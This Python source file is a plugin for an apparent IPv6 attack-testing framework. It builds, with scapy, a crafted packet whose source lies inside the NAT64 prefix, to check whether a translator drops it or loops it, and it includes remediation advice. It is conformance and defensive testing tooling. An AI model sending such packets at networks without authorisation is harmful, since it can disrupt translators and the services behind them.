"""NAT64 hairpinning loop (survey 3.2).

Root cause: if a NAT64 accepts an IPv6 packet whose SOURCE address lies inside the NAT64
prefix, it can translate and re-inject it so the packet loops back through itself (two
IPv6 clients reaching each other's external bindings). RFC 6146 Sec 5.4 requires the
NAT64 to DROP any IPv6 packet whose source is in Pref64::/n - a stateless, one-line
check. This module crafts exactly that packet (source and destination both inside the
NAT64 prefix) so you can confirm a translator enforces the rule rather than looping.
"""
from __future__ import annotations

from scapy.layers.inet import UDP
from scapy.layers.inet6 import IPv6
from scapy.packet import Raw

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class Hairpin(AttackPlugin):
    id = "nat64-hairpin"
    name = "NAT64 hairpinning loop"
    category = "nat64"
    aliases = ("hairpin",)
    description = (
        "Send an IPv6 packet whose source is inside the NAT64 prefix (RFC 6146 Sec 5.4 "
        "says MUST drop) to test for a hairpinning loop through the translator."
    )
    survey_ref = "3.2"
    rfc_refs = ("RFC 6146 Sec 5.4",)
    efficacy = (
        "A conformance test: only bites a NAT64 that fails to drop a source inside its own "
        "prefix (RFC 6146 Sec 5.4 requires drop); a compliant translator drops it."
    )
    severity = "medium"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("prefix", "NAT64 prefix (Pref64::/96)", default="64:ff9b::/96"),
            PluginOption("v4-src", "IPv4 embedded in the (illegal) source address",
                         default="203.0.113.10"),
            PluginOption("v4-dst", "IPv4 embedded in the destination address",
                         default="8.8.8.8"),
            PluginOption("gateway", "on-link next-hop (NAT64/router) IPv6 to send via",
                         default=None),
            PluginOption("router-mac", "explicit next-hop MAC (skips ND resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        prefix = ctx.opt("prefix", "64:ff9b::/96")
        src6 = wire.embed_ipv4(prefix, ctx.opt("v4-src", "203.0.113.10"))  # the violation
        dst6 = wire.embed_ipv4(prefix, ctx.opt("v4-dst", "8.8.8.8"))

        nexthop = ctx.opt("gateway") or dst6
        nmac = wire.peer_mac(nexthop, ctx.interface,
                             sending=ctx.mode.sends_packets, explicit=ctx.opt("router-mac"))
        eth = wire.ether_for(dst6, src_mac, nmac)
        return [eth / IPv6(src=src6, dst=dst6, hlim=64) / UDP(sport=40000, dport=53) / Raw(b"\x00" * 8)]

    def remediation(self) -> str:
        return (
            "Drop IPv6 packets whose source is within Pref64::/n (RFC 6146 Sec 5.4); this is "
            "a stateless ingress check at the translator."
        )
